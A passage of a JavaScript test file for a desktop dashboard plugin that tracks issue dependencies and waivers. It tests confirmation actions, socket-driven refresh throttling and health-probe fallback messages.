  h.respond(depsRow()); assert.deepEqual(await h.options.deps.queryFn(), depsRow())
})

test('deps: waivers list who waived and when; an unreadable or older-host history is never none waived', async () => {
  const h = await harness(); h.render('page')
  assert.match(depsText(h), /#14 no longer waits on #5 — waived by desktop at 2026-11-03T10:00:00Z/)
  assert.match(depsText(h), /keeps who waived it and when/)
  assert.doesNotMatch(depsText(h), /who waived it is not recorded|Waiver history unavailable/)
  h.queries.deps = h.good(depsFixture({ waivers: [{ issue: 14, on: 5, by: null, at: null }] })); h.render('page')
  assert.match(depsText(h), /#14 no longer waits on #5 — waived by not recorded at a time not recorded/)
  h.queries.deps = h.good(depsFixture({ waivers_available: false, waivers_total: 0, waivers: [] })); h.render('page')
  assert.match(depsText(h), /Waiver history unavailable · not read\. This is not a claim that none were waived\./)
  assert.match(depsText(h), /#12 waits on #5/)
  // The dependency record unavailable says nothing about the waivers, and the other way round.
  h.queries.deps = h.good(depsFixture({ available: false, total: 0, deps: [] })); h.render('page')
  assert.match(depsText(h), /Dependency record unavailable/); assert.match(depsText(h), /#14 no longer waits on #5/)
  const older = depsFixture(); delete older.waivers; delete older.waivers_available; delete older.waivers_total
  h.queries.deps = h.good(older); h.render('page')
  assert.match(depsText(h), /Waivers are not reported by this host version\./)
  h.queries.deps = h.good(depsFixture({ waivers_total: 60, waivers: Array.from({ length: 50 }, (_, i) => ({ issue: 100 + i, on: 5, by: 'operator', at: null })) }))
  h.render('page'); assert.match(depsText(h), /Showing 50 of 60 waivers\./)
})

test('deps: a malformed or partial waiver group is rejected before cache', async () => {
  const h = await harness(); h.render('page')
  const w = patch => depsFixture({ waivers: [{ ...depsFixture().waivers[0], ...patch }] })
  const bad = [depsFixture({ waivers_available: 'yes' }), depsFixture({ waivers_total: 2 }), depsFixture({ waivers: null }),
    depsFixture({ waivers_available: false }), { ...depsFixture(), waivers_total: undefined }, { ...depsFixture(), waivers: undefined },
    w({ issue: 0 }), w({ on: '5' }), w({ on: 14 }), w({ by: 'Some One' }), w({ by: '/home/x' }), w({ at: 'yesterday' }), w({ by: undefined }), depsFixture({ waivers: [null] })]
  for (const payload of bad) {
    h.respond(payload)
    await assert.rejects(h.options.deps.queryFn(), /Invalid deps response/, JSON.stringify(payload).slice(0, 160))
  }
  const older = depsFixture(); delete older.waivers; delete older.waivers_available; delete older.waivers_total
  h.respond(older); assert.deepEqual(await h.options.deps.queryFn(), older)
})

// The drawer opened on an issue-fix run: the page dependency read is cached, the /pr read names
// the issue (#1301).
async function depsDrawer(pr, issue, deps) {
  const h = await harness()
  h.queries.now = h.good({ runs: [{ pr, seat: 'issue_fixer', head: 'aaaaaaa', state: 'waiting', why: 'waiting' }],
    counts: { waiting: 1 }, pacing: {}, available: true })
  const data = { repo: 'fixture/repo', loop: 'fixture-loop', pr, cap: 3, ledger_available: true, stuck: [], turns: [],
    verdicts: {}, rulings: [], breach: null, findings: [], decisions: [], turns_total: 0, rulings_total: 0, read_at: 1800000000 }
  if (issue !== undefined) data.issue = issue
  h.queries.pr = h.good(data)
  h.queries.deps = deps || h.good(depsFixture())
  h.render('page')
  h.buttons(h.tree()).find(n => n.type === 'button' && h.text([n]).includes('#' + pr)).props.onClick()
  h.render('page')
  const text = () => h.text([h.flatten(h.tree()).find(n => n.props?.['aria-label'] === 'Drawer issue dependencies')])
  return { h, data, text }
}

test('drawer: an issue or its fix PR lists that issue dependencies and waivers from the cached read, starting no read', async () => {
  const waived = depsFixture({ waivers_total: 2, waivers: [{ issue: 12, on: 7, by: 'operator', at: '2026-11-04T10:00:00Z' }, depsFixture().waivers[0]] })
  for (const [pr, context] of [[12, /Issue #12, worked by the issue fixer\./], [40, /This PR is the issue fix for #12, as the ledger recorded it\./]]) {
    const { h, text } = await depsDrawer(pr, 12, (await harness()).good(waived))
    assert.match(text(), context)
    assert.match(text(), /#12 waits on #5/); assert.match(text(), /#12 waits on #6/)
    assert.doesNotMatch(text(), /#13 waits on #5|#14 no longer waits/)
    assert.match(text(), /#12 no longer waits on #7 — waived by operator at 2026-11-04T10:00:00Z/)
    assert.match(text(), /From the page dependency read · read/)
    // The drawer subscribes to the page read under the same key and never starts one.
    assert.equal(h.options.deps.enabled, false)
    assert.equal(JSON.stringify(h.options.deps.queryKey), '["diaktoros","deps","fixture-loop"]')
    assert.equal(h.options.deps.refetchInterval, undefined)
    assert.equal(h.calls.filter(c => typeof c === 'string' && c.startsWith('/deps')).length, 0)
    assert.equal(h.buttons([h.flatten(h.tree()).find(n => n.props?.['aria-label'] === 'Drawer issue dependencies')]).length, 0)
  }
  const { h, text } = await depsDrawer(5, 5)
  assert.match(text(), /#12 waits on #5/); assert.match(text(), /#13 waits on #5/); assert.match(text(), /#14 no longer waits on #5/)
  h.advance(300000); h.render('page')
  assert.match(text(), /From the last good dependency read; not current\./)
  assert.match(text(), /#12 waits on #5/)
})

test('drawer: unknown or no issue context, an unread, unavailable or cut list are said, never guessed', async () => {
  let d = await depsDrawer(41, null)
  assert.match(d.text(), /No issue context: the ledger records no issue fix for #41/)
  assert.doesNotMatch(d.text(), /waits on/)
  d = await depsDrawer(41, undefined)
  assert.match(d.text(), /Issue context unknown: the ledger did not say which issue #41 belongs to/)
  d = await depsDrawer(12, 12, (await harness()).loading())
  assert.match(d.text(), /Dependencies for #12: not read · the page section Issue dependencies reads them; the drawer does not start a read\./)
  d = await depsDrawer(12, 12, (await harness()).good(depsFixture({ available: false, total: 0, deps: [], waivers_available: false, waivers_total: 0, waivers: [] })))
  assert.match(d.text(), /Dependency record unavailable · not read\. This is not a claim that #12 has none\./)
  assert.match(d.text(), /Waiver history unavailable · not read\./)
  assert.doesNotMatch(d.text(), /No declared dependency involves/)
  d = await depsDrawer(99, 99)
  assert.match(d.text(), /No declared dependency involves #99\./)
  const cut = depsFixture({ total: 60, deps: Array.from({ length: 50 }, (_, i) => ({ ...depsFixture().deps[0], issue: 100 + i })) })
  d = await depsDrawer(99, 99, (await harness()).good(cut))
  assert.match(d.text(), /None of the 50 dependencies read involve #99; 10 more were not read\./)
  assert.doesNotMatch(d.text(), /No declared dependency involves/)
  d = await depsDrawer(5, 5, (await harness()).good(cut))
  assert.match(d.text(), /Only 50 of 60 dependencies were read; #5 may have more\./)
  // #2476: a cut waiver list is said too, whether or not a waiver read involves the issue.
  const cutWaivers = depsFixture({ waivers_total: 60, waivers: Array.from({ length: 50 }, (_, i) => ({ issue: 100 + i, on: i === 0 ? 7 : 200, by: 'operator', at: null })) })
  d = await depsDrawer(99, 99, (await harness()).good(cutWaivers))
  assert.match(d.text(), /None of the 50 waivers read involve #99; 10 more were not read\./)
  d = await depsDrawer(7, 7, (await harness()).good(cutWaivers))
  assert.match(d.text(), /#100 no longer waits on #7/)
  assert.match(d.text(), /Only 50 of 60 waivers were read; #7 may have more\./)
  d = await depsDrawer(99, 99)
  assert.doesNotMatch(d.text(), /waivers read|waivers were read/)
  // A malformed issue context never reaches the cache.
  d.h.respond({ ...d.data, issue: '12' }); await assert.rejects(d.h.options.pr.queryFn(), /Invalid pr response/)
  d.h.respond({ ...d.data, issue: 0 }); await assert.rejects(d.h.options.pr.queryFn(), /Invalid pr response/)
  d.h.respond({ ...d.data, ledger_available: false, issue: 12, stuck: [], turns: [] }); await assert.rejects(d.h.options.pr.queryFn(), /Invalid pr response/)
})

test('deps: Refresh and Retry re-read the selected loop own /deps endpoint', async () => {
  const h = await harness(); h.render('page')
  h.queries.deps = { ...h.good(depsFixture()), refetch: () => h.options.deps.queryFn() }
  h.render('page'); h.respond(depsFixture())
  const before = h.calls.length
  await h.buttons([depsRegion(h)]).find(b => b.props.children === 'Refresh dependencies').props.onClick()
  assert.deepEqual(h.calls.slice(before), ['/deps?loop=fixture-loop'])
  // A verified read draws no Retry; a failed one does, and it re-reads the same endpoint.
  assert.equal(h.buttons([depsRegion(h)]).find(b => b.props.children === 'Retry'), undefined)
  h.queries.deps = { ...h.fail(depsFixture()), refetch: () => h.options.deps.queryFn() }; h.render('page')
  await h.buttons([depsRegion(h)]).find(b => b.props.children === 'Retry').props.onClick()
  assert.deepEqual(h.calls.slice(before), ['/deps?loop=fixture-loop', '/deps?loop=fixture-loop'])
})

test('actions: declare dependency previews B waits on A, confirms the six-key body and reads back', async () => {
  const h = await harness(); selectDeps(h); await previewDeps(h)
  assert.equal(h.calls.at(-1), '/actions?loop=fixture-loop&action=depends&pr=12&on=5')
  assert.match(h.text(h.tree()), /fixture\/repo · #12 waits on #5/)
  assert.match(h.text(h.tree()), /records #12 waits on #5/)
  actionButton(h, 'Confirm dependency').props.onClick(); const d = depsDialog(h)
  assert.equal(d.props.title, 'Declare this dependency?')
  for (const re of [/Loop fixture-loop/, /fixture\/repo/, /#12 waits on #5/, /merged into the loop's base/, /one already running is not recalled/,
    /nothing is written/, /Equivalent CLI: hermes dk depends --loop fixture-loop --issue 12 --on 5\./]) assert.match(d.props.description, re)
  h.actionResult(() => Promise.resolve({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: '', ok: true, status: 'verified', reason: '#12 waits on #5' }))
  await d.props.onConfirm(); await d.props.onConfirm()
  assert.equal(h.actionCalls.length, 1)
  assert.deepEqual(JSON.parse(JSON.stringify(h.actionCalls[0])), { method: 'POST', body: { loop: 'fixture-loop', action: 'depends', pr: 12, seat: null, on: 5, confirmation: 'opaque-deps-identity' } })
  assert.match(h.text(h.tree()), /Backend verified the dependency for loop fixture-loop: #12 waits on #5\./)
  assert.ok(depsInvalidated(h))
  assert.equal(actionButton(h, 'Confirm dependency'), undefined)
})

test('actions: waive dependency names the waiver and its CLI, and reads back', async () => {
  const h = await harness(); selectDeps(h, 'waive'); await previewDeps(h, depsPlan({ action: 'waive', reason: "removes #12's dependency on #5" }))
  assert.equal(h.calls.at(-1), '/actions?loop=fixture-loop&action=waive&pr=12&on=5')
  actionButton(h, 'Confirm waiver').props.onClick(); const d = depsDialog(h)
  assert.equal(d.props.title, 'Waive this dependency?')
  for (const re of [/waive: #12 no longer waits on #5/, /next watchdog sweep releases issue 12/, /records the waiver as desktop, with when/,
    /Equivalent CLI: hermes dk depends --loop fixture-loop --issue 12 --waive 5\./]) assert.match(d.props.description, re)
  h.actionResult(() => Promise.resolve({ loop: 'fixture-loop', repo: 'fixture/repo', read_at: 1800000000, head: '', ok: true, status: 'verified', reason: '' }))
  await d.props.onConfirm()
  assert.deepEqual(JSON.parse(JSON.stringify(h.actionCalls[0].body)), { loop: 'fixture-loop', action: 'waive', pr: 12, seat: null, on: 5, confirmation: 'opaque-deps-identity' })
  assert.match(h.text(h.tree()), /Backend verified the waiver for loop fixture-loop: #12 no longer waits on #5\./)
  assert.ok(depsInvalidated(h))
})

test('actions: a refused dependency preview offers no confirmation and writes nothing', async () => {
  for (const [on, reason] of [['5', 'a cycle: #12 → #5 → #6 → #12'], ['12', '#12 cannot depend on itself'],
    ['7', '#7 is a pull request; a dependency joins two issues of this repository']]) {
    const h = await harness(); selectDeps(h, 'depends', '12', on)
    await previewDeps(h, depsPlan({ on: Number(on), eligible: false, confirmation: '', reason }))
    assert.match(h.text(h.tree()), new RegExp(reason.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')))
    assert.match(h.text(h.tree()), /Host refused/)
    assert.equal(actionButton(h, 'Confirm dependency'), undefined)
    assert.equal(h.actionCalls.length, 0)
  }
})

test('actions: stale dependency confirmation (409) is not success and needs a fresh preview', async () => {
  const h = await harness(); selectDeps(h); await previewDeps(h)
  h.actionResult(() => Promise.reject(Object.assign(new Error('409: {"detail":"Action confirmation is stale or unavailable; preview again."}'), { status: 409 })))
  actionButton(h, 'Confirm dependency').props.onClick(); await depsDialog(h).props.onConfirm()
  // The host's stale detail is raised before any write, so the page may say nothing was recorded.
  assert.doesNotMatch(h.text(h.tree()), /Backend verified|stale or unavailable; preview again|may have written/)
  assert.match(h.text(h.tree()), /HTTP 409 · Confirmation refused: the target changed since the preview, so nothing was recorded/)
  assert.equal(actionButton(h, 'Confirm dependency'), undefined)
  assert.ok(depsInvalidated(h))
  await previewDeps(h); assert.ok(actionButton(h, 'Confirm dependency'))
  // Changing the waited-on issue after the preview retargets nothing.
  actionButton(h, 'Confirm dependency').props.onClick(); const d = depsDialog(h)
  actionInput(h, 'Waits on issue').props.onChange({ target: { value: '6' } })
  await d.props.onConfirm(); assert.equal(h.actionCalls.length, 1)
})

// #2149: both dependency actions share the catch. Only the exact stale detail says nothing was
// recorded; an interrupted perform's 409 and a transport failure may have written.
test('actions: depends and waive say nothing was recorded only for the stale detail; any other failure may have written', async () => {
  for (const action of ['depends', 'waive']) {
    const confirmLabel = action === 'depends' ? 'Confirm dependency' : 'Confirm waiver'
    for (const [rejection, expect, refuse] of [
      [STALE, /HTTP 409 · Confirmation refused: the target changed since the preview, so nothing was recorded\. Read a fresh preview\./, /may have written|stale or unavailable; preview again/],
      ['409: {"detail":"Action outcome unavailable; inspect state before retrying."}', /could not be verified\. It may have written/, /nothing was recorded|Confirmation refused/],
      ['network down /private/token ghp_secret', /could not be verified\. It may have written/, /nothing was recorded|Confirmation refused|ghp_secret|\/private\/token/]]) {
      const h = await harness(); selectDeps(h, action); await previewDeps(h, depsPlan({ action }))
      actionButton(h, confirmLabel).props.onClick()
      h.actionResult(() => Promise.reject(new Error(rejection)))
      await depsDialog(h).props.onConfirm()
      assert.equal(h.actionCalls.length, 1, action)
      assert.match(h.text(h.tree()), expect, action); assert.doesNotMatch(h.text(h.tree()), refuse, action)
      assert.doesNotMatch(h.text(h.tree()), /Backend verified/, action)
      assert.equal(actionButton(h, confirmLabel), undefined, action); assert.equal(depsDialog(h), undefined, action)
      assert.ok(depsInvalidated(h), action)
    }
  }
})

test('actions: malformed dependency previews are rejected before confirmation', async () => {
  const h = await harness(); selectDeps(h)
  for (const extra of [{ on: 6 }, { on: null }, { pr: 13 }, { action: 'waive' }, { seat: 'reviewer' }, { head: 'a'.repeat(40) },
    { confirmation: '' }, { repo: '' }, { loop: 'other' }]) {
    await previewDeps(h, depsPlan(extra)); assert.equal(actionButton(h, 'Confirm dependency'), undefined, JSON.stringify(extra))
    assert.match(h.text(h.tree()), /could not be verified/)
  }
  const e = await harness(); selectAction(e)
  await previewAction(e, actionPlan({ on: 5 })); assert.equal(actionButton(e, 'Confirm escalation'), undefined)
})

test('actions: a dependency preview needs both issue numbers and invalid input never reads', async () => {
  const h = await harness()
  for (const [issue, on] of [['12', ''], ['', '5'], ['0', '5'], ['12', '1e3'], ['12', ' 5 '], ['-1', '5']]) {
    selectDeps(h, 'depends', issue, on); const before = h.calls.length
    assert.equal(actionButton(h, 'Preview dependency').props.disabled, true)
    await actionButton(h, 'Preview dependency').props.onClick(); assert.equal(h.calls.length, before)
  }
})

// #647: execute the actual registration/callback; transport fixtures deliver already-parsed SDK frames.
const invalidation = () => ({ event: 'invalidate', version: 1 })
test('socket: one registration validates hints, excludes client focus and cleans up late callbacks', async () => {
  const h = await harness()
  assert.equal(h.sockets.length, 1)
  assert.equal(h.sockets[0].path, '/events')
  h.render(PANE)
  h.render('page')
  h.render('status')
  assert.equal(h.sockets.length, 1, 'mounts never create transports')
  for (const message of [null, [], 'invalidate', {}, { event: 'other', version: 1 },
    { event: 'invalidate', version: 2 }, { event: 'invalidate', version: '1' },
    { ...invalidation(), data: { runs: [] } }]) h.sockets[0].callback(message)
  assert.equal(h.calls.length, 0)
  h.sockets[0].callback(invalidation())
  // #3036: two refreshes, the views a run changes and, as this is the first hint, the gapped ones.
  assert.equal(h.calls.length, 2)
  const [hinted, gapped] = h.calls
  for (const filter of [hinted, gapped]) assert.equal(JSON.stringify(filter.queryKey), '["diaktoros"]')
  const takes = filter => ['now', 'overview', 'loops', 'pr', 'stats', 'settings', 'hooks', 'records',
    'focus', 'unknown', 'actions', 'health'].filter(kind => filter.predicate({ queryKey: ['diaktoros', kind, 'loop', 647] }))
  assert.deepEqual(takes(hinted), ['now', 'overview', 'loops', 'pr', 'records'])
  assert.deepEqual(takes(gapped), ['settings', 'hooks'])
  assert.equal(h.options.now.refetchInterval, 30000)
  assert.equal(h.options.overview.refetchInterval, 30000)
  // With no socket, loops and settings still read again on their own (#3036).
  assert.equal(h.options.loops.refetchInterval, 60000)
  assert.equal(h.options.settings.refetchInterval, 120000)
  h.dispose()
  h.sockets[0].callback(invalidation())
  h.dispose()
  assert.equal(h.calls.length, 2)
  assert.equal(h.sockets[0].closed, 1)
  assert.equal(h.listenerCount(), 0)
  assert.equal(h.timerCount(), 0)
})

// #3036: a worker sends a hint every 5 s. The views a run changes and loop discovery follow
// each one; settings and hooks are refreshed at once and then once per 30 s, a hint inside the
// gap answered when it ends; stats is left to its minute poll. Counted over a two-minute run.
test('socket: a burst of hints refreshes settings and hooks once per 30 s, stats never', async () => {
  const h = await harness()
  h.render('page')
  const kinds = () => h.calls.filter(call => call && call.predicate).map(call =>
    ['now', 'loops', 'settings', 'stats'].filter(kind => call.predicate({ queryKey: ['diaktoros', kind] })).join())
  for (let second = 0; second < 120; second += 5) { h.sockets[0].callback(invalidation()); h.advance(5000) }
  const counted = kinds()
  assert.equal(counted.filter(k => k === 'now,loops').length, 24, 'every hint refreshes the live views and discovery')
  // At 0 s (the first hint), then at 30, 60, 90 and 120 s: each the end of a gap with hints
  // inside it, answered then, not dropped. Before #3036 it was one refresh per hint, 24.
  assert.equal(counted.filter(k => k === 'settings').length, 5)
  assert.ok(!counted.some(k => k.includes('stats')), 'stats is never hint-refreshed')
  h.advance(60000)                     // no hint since the last answer: nothing more
  assert.equal(kinds().filter(k => k === 'settings').length, 5)
  h.sockets[0].callback(invalidation())  // quiet for a gap: the next hint refreshes them at once
  assert.equal(kinds().filter(k => k === 'settings').length, 6)
  h.dispose()
  assert.equal(h.timerCount(), 0, 'dispose clears the gap')
})

// #3036 review F1: a hint inside the settings gap may be the selected loop being removed. Discovery
// is re-read on that hint, not at the end of the gap, and the hook control waits for the read.
test('socket: a loop removed inside the gap is re-read at once and its controls wait for it', async () => {
  const h = await harness()
  h.render('page')
  h.sockets[0].callback(invalidation())
  h.advance(5000)
  const before = h.calls.length
  h.sockets[0].callback(invalidation())
  const second = h.calls.slice(before).filter(call => call && call.predicate)
  assert.ok(second.some(call => call.predicate({ queryKey: ['diaktoros', 'loops'] })),
    'the second hint re-reads discovery')
  assert.ok(!second.some(call => call.predicate({ queryKey: ['diaktoros', 'settings'] })), 'settings waits for the gap')
  // The re-read is in flight: the hook control is shown but cannot act on the old discovery.
  h.queries.loops = { ...h.queries.loops, isFetching: true }
  h.render('page')
  assert.equal(hookButton(h).props.disabled, true, 'disabled until the read lands')
  // The read lands without the loop: no hook control is drawn for it.
  h.queries.loops = h.good({ loops: [] })
  h.render('page')
  assert.equal(hookButton(h), undefined, 'no control acts on a removed loop')
  assert.equal(h.hookCalls.length, 0)
  h.dispose()
})

test('socket: re-register closes the previous subscription and old disposal cannot clear the new REST', async () => {
  const h = await harness()
  const oldDispose = h.disposers[0]
  h.registerAgain()
  assert.equal(h.sockets.length, 2)
  assert.equal(h.sockets[0].closed, 1)
  assert.equal(h.listenerCount(), 1)
  h.sockets[0].callback(invalidation())
  assert.equal(h.calls.length, 0)
  oldDispose()
  h.sockets[1].callback(invalidation())
  assert.equal(h.calls.length, 2)     // the hinted views and, first hint, the gapped ones (#3036)
  h.render(PANE)
  h.respond(stalled([]))
  await h.options.now.queryFn()
  assert.equal(h.calls.at(-1), '/now?loop=fixture-loop')
  h.dispose()
  assert.equal(h.sockets[1].closed, 1)
})

function healthFixture(loop = 'fixture-loop') {
  return { loop, repo: 'fixture/repo', offline: false, read_at: 1800000000,
    checks: [{ name: 'tokens', status: 'verified', detail: 'Synthetic verified check', fix: '', paused: false }],
    counts: { verified: 1 } }
}

for (const [failure, reason] of [[new Error('403: {"detail":"private caller"}'), 'caller'],
  [new Error('private transport'), 'unreachable'], [new Error('503: {"detail":"private"}'), 'http503'],
  // #2538, as the docs say: a status is read from a brace-delimited body, parsed or not.
  [new Error('503: {not json}'), 'http503'], [new Error('503: []'), 'unreachable'],
  [new Error('503: <html>private</html>'), 'unreachable']]) {
  test('health fallback retains validated local checks and honest disclosure: ' + failure.message, async () => {
    const h = await harness(); h.render('page')
    const offline = { ...healthFixture(), offline: true, checks: [
      { name: 'local profile', status: 'mismatch', detail: 'Local profile requires attention', fix: '', paused: false },
      { name: 'GitHub', status: 'unknown', detail: 'Not probed offline', fix: '', paused: false }
    ], counts: { mismatch: 1, unknown: 1 } }
    h.respond(offline); h.readFails('&probe=1', failure)
    const data = await h.options.health.queryFn()
    assert.equal(data.offline, true); assert.equal(data.probeFailure, reason)
    assert.deepEqual(h.calls, ['/health?loop=fixture-loop&probe=1', '/health?loop=fixture-loop'])
    h.queries.health = h.good(data); h.render('page')
    const text = h.text(h.tree())
    assert.match(text, /Local profile requires attention/)
    assert.match(text, { caller: /GitHub not probed from this caller/, unreachable: /GitHub probe unavailable/,
      http503: /Probed health read failed \(HTTP 503\)/ }[reason])
    assert.doesNotMatch(text, /Automatically read when this loop opens|private caller|private transport|"detail"/)
    h.dispose()
  })
}

// #1150: the three ways a probed health read can fall short are told apart, never conflated.
async function healthAfterProbe(probe) {
  const h = await harness(); h.render('page')
  h.respond({ ...healthFixture(), offline: true }); probe(h)
  const data = await h.options.health.queryFn()
  h.queries.health = h.good(data); h.render('page')
  return { h, data, text: h.text(h.tree()) }
}

// A 503 proves only that the probed read failed: the host maps every unexpected error in the
// whole read to it (local or a network probe that raised), and a proxy can answer 503 too.
// (A non-JSON 503 body parses as no status at all and stays the transport wording.)
for (const [label, failure] of [
  ['host body', new Error('503: {"detail":"Desktop read unavailable; retry the read."}')],
  ['no host detail', new Error('503: {"error":"upstream unavailable"}')]]) {
  test('health probe 503 is disclosed origin-neutrally, never as GitHub or local state: ' + label, async () => {
    const { h, data, text } = await healthAfterProbe(h => h.readFails('&probe=1', failure))
    assert.equal(data.offline, true); assert.equal(data.probeFailure, 'http503')
    assert.deepEqual(h.calls, ['/health?loop=fixture-loop&probe=1', '/health?loop=fixture-loop'])
    assert.match(text, /Probed health read failed \(HTTP 503\); this response does not say where or why\. Local checks only\./)
    assert.doesNotMatch(text, /GitHub probe|local state|Host read failed|Desktop read unavailable|retry the read|upstream/)
    // The offline fallback is a verified read: one quiet line, no Retry box.
    assert.equal(h.buttons(h.tree()).some(b => b.props.children === 'Retry'), false)
    h.dispose()
  })
}

test('health probe transport failure keeps the offline unreachable wording', async () => {
  const { h, data, text } = await healthAfterProbe(h => h.readFails('&probe=1', new Error('private transport')))
  assert.equal(data.probeFailure, 'unreachable')
  assert.match(text, /GitHub probe unavailable: the probe request could not be completed\. Local checks only\./)
  assert.doesNotMatch(text, /HTTP 503|local state|private transport/)
  h.dispose()
})

test('health GitHub failure inside a successful probe stays a GitHub disclosure', async () => {
  const h = await harness(); h.render('page')
  h.respond({ ...healthFixture(), checks: [{ name: 'hooks', status: 'unknown', paused: false, fix: '',
    detail: 'could not read the complete GitHub hooks listing' }], counts: { unknown: 1 } })
  const data = await h.options.health.queryFn()
  assert.equal(data.offline, false); assert.equal(data.probeFailure, null)
  assert.deepEqual(h.calls, ['/health?loop=fixture-loop&probe=1'])
  h.queries.health = h.good(data); h.render('page')
  const text = h.text(h.tree())
  assert.match(text, /could not read the complete GitHub hooks listing/)
  assert.doesNotMatch(text, /HTTP 503|GitHub probe unavailable|Local checks only/)
  h.dispose()
})

test('health fallback rejects malformed, wrong-loop and non-offline replies without inventing checks', async () => {
  const h = await harness(); h.render('page')
  for (const extra of [{ offline: false }, { loop: 'other' }, { checks: [null] }, { counts: {} }]) {
    h.respond({ ...healthFixture(), offline: true, ...extra }); h.readFails('&probe=1', new Error('403: {}'))
    await assert.rejects(h.options.health.queryFn(), { code: 'INVALID_RESPONSE' })
  }
  h.respond({ ...healthFixture(), offline: true })
  await assert.rejects(h.options.health.queryFn(), { code: 'INVALID_RESPONSE' })
  h.dispose()
})

test('health automatic selection uses stable probe identity and explicit bounded refresh policy', async () => {
  const h = await harness()
  h.render('page')
  const opts = h.options.health
  assert.equal(JSON.stringify(opts.queryKey), '["diaktoros","health","fixture-loop","probe"]')
  assert.equal(opts.enabled, true)
  assert.equal(opts.retry, false)
  assert.equal(opts.retryOnMount, false)
  assert.equal(opts.refetchInterval, false)
  assert.equal(opts.refetchOnReconnect, false)
  assert.equal(opts.staleTime, 600000)
  h.respond(healthFixture())
  await opts.queryFn()
  assert.equal(h.calls.at(-1), '/health?loop=fixture-loop&probe=1')
  assert.equal(h.buttons(h.tree()).some(b => b.props.children === 'Probe GitHub'), false)
  h.dispose()
})

test('health rejects wrong-loop, malformed nested checks and dishonest counts', async () => {
  const h = await harness(); h.render('page')
  for (const extra of [{ loop: 'other' }, { checks: [null] }, { counts: { verified: 2 } },
    { checks: [{ name: 'bad', status: 'verified' }] }, { read_at: -1 }]) {
    h.respond({ ...healthFixture(), ...extra })
    await assert.rejects(h.options.health.queryFn(), { code: 'INVALID_RESPONSE' })
  }
  h.dispose()
})

// Dependency-free proof that every read panel's Retry reaches the query's real REST path.
// (The optional real-cache block below repeats this through a real QueryObserver.)
const READ_LABELS = { health: 'Health', stats: 'Seat turns · 7d', settings: 'Settings',
  records: 'Local records', hooks: 'Webhook delivery', overview: 'Across all loops' }
const READ_ENDPOINTS = { health: '/health?loop=fixture-loop&probe=1',
  stats: '/stats?view=turns&since=7d&loop=fixture-loop', settings: '/settings',
  records: '/records?loop=fixture-loop', hooks: '/hooks?loop=fixture-loop', overview: '/overview' }
for (const kind of Object.keys(READ_ENDPOINTS)) {
  test('read Retry invokes its own REST read (no click-only panel): ' + kind, async () => {
    const h = await harness()
    if (kind === 'overview') h.queries.loops = h.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
    h.render('page')
    h.respond(kind === 'health' ? healthFixture() : h.queries[kind].data)
    h.queries[kind] = { ...h.good(undefined), isError: true, isLoading: false,
      data: undefined, error: new Error('fixture backend offline'),
      refetch: () => h.options[kind].queryFn() }
    h.render('page')
    const sentence = READ_LABELS[kind] + ': no verified data available.'
    const regions = h.flatten(h.tree()).filter(n => typeof n === 'object' &&
      h.text([n]).includes(sentence) && h.buttons([n]).some(b => b.props.children === 'Retry'))
    assert.ok(regions.length >= 1, kind + ' renders its own Retry status')
    const retry = h.buttons([regions.at(-1)]).filter(b => b.props.children === 'Retry')
    assert.equal(retry.length, 1)
    const before = h.calls.length
    await retry[0].props.onClick()
    assert.equal(h.calls.length, before + 1)
    assert.equal(h.calls.at(-1), READ_ENDPOINTS[kind])
    h.dispose()
  })
}

// Real-cache acceptance mode: tests/run_desktop_query_core.py supplies the locked
// tests/query-core dependency and requires every named case below (no skips).
// Direct developer opt-in also accepts DIAKTOROS_QUERY_CORE as an explicit ESM entry.
if (process.env.DIAKTOROS_QUERY_CORE) {
  // Model a browser for QueryObserver's built-in polling, not a plugin-owned timer/transport.
  globalThis.window = {}
  const { QueryClient, QueryObserver } = await import(process.env.DIAKTOROS_QUERY_CORE)
  delete globalThis.window
  const settle = async client => {
    for (let i = 0; i < 200 && client.isFetching(); i++) await new Promise(resolve => setTimeout(resolve, 5))
    assert.equal(client.isFetching(), 0, 'REST refresh settled')
  }
  test('health real TanStack mounted page: adapter follows selection, fallback and Retry', async () => {
    const client = new QueryClient({ defaultOptions: { queries: { retry: false, gcTime: Infinity } } })
    const a = await harness({ queryClient: client, HealthObserver: QueryObserver })
    const b = await harness({ queryClient: client, HealthObserver: QueryObserver })
    const calls = () => [...a.calls, ...b.calls]
    try {
      a.respond(healthFixture()); b.respond(healthFixture())
      a.render('page'); b.render('page'); await settle(client)
      assert.deepEqual(calls(), ['/health?loop=fixture-loop&probe=1'], 'mounted pages launch one probe without extracted options')
      assert.equal(a.healthResult().data, b.healthResult().data)
      assert.deepEqual(Array.from(a.options.health.queryKey), ['diaktoros', 'health', 'fixture-loop', 'probe'])
      assert.equal(a.options.health.staleTime, 600000)
      assert.equal(a.options.health.refetchInterval, false)
      assert.match(a.text(a.tree()), /Health/)
      a.unmount(); a.render('page'); await settle(client)
      a.render('page'); b.sockets[0].callback(invalidation()); await settle(client)
      assert.equal(calls().length, 1, 'fresh actual remount, rerender and socket do not repeat probe')

      a.queries.loops = a.good({ loops: [{ id: 'fixture-loop' }, { id: 'other-loop' }] })
      a.render('page')
      a.respond({ ...healthFixture('other-loop'), offline: true })
      a.readFails('&probe=1', new Error('private transport'))
      a.buttons(a.tree()).find(button => button.props.children === 'other-loop').props.onClick()
      await settle(client)
      assert.deepEqual(a.calls.slice(-2), ['/health?loop=other-loop&probe=1', '/health?loop=other-loop'])
      assert.equal(a.healthResult().data.loop, 'other-loop')
      assert.equal(a.healthResult().data.probeFailure, 'unreachable')
      assert.doesNotMatch(a.text(a.tree()), /private transport/)
      const count = calls().length
      a.queries.loops = a.good({ loops: [{ id: 'other-loop' }] })
      a.unmount(); a.render('page'); await settle(client)
      assert.equal(calls().length, count, 'fresh fallback remount repeats neither request')

      a.respond(healthFixture('other-loop'))
      await a.buttons(a.tree()).find(button => button.props.children === 'Refresh GitHub').props.onClick()
      await settle(client)
      assert.equal(a.calls.at(-1), '/health?loop=other-loop&probe=1')
      assert.equal(calls().length, count + 1)
      assert.equal(a.healthResult().data.offline, false)
      a.readFails('/health')
      await a.buttons(a.tree()).find(button => button.props.children === 'Refresh GitHub').props.onClick()
      await settle(client)
      assert.equal(a.healthResult().isError, true)
      const sentence = 'Health: showing last good data, not current status'
      const region = a.flatten(a.tree()).filter(node => typeof node === 'object' &&
        a.text([node]).includes(sentence) && a.buttons([node]).some(button => button.props.children === 'Retry')).at(-1)
      assert.ok(region, 'observer notification rerenders the mounted Health error without injected result')
      a.respond(healthFixture('other-loop'))
      const before = calls().length
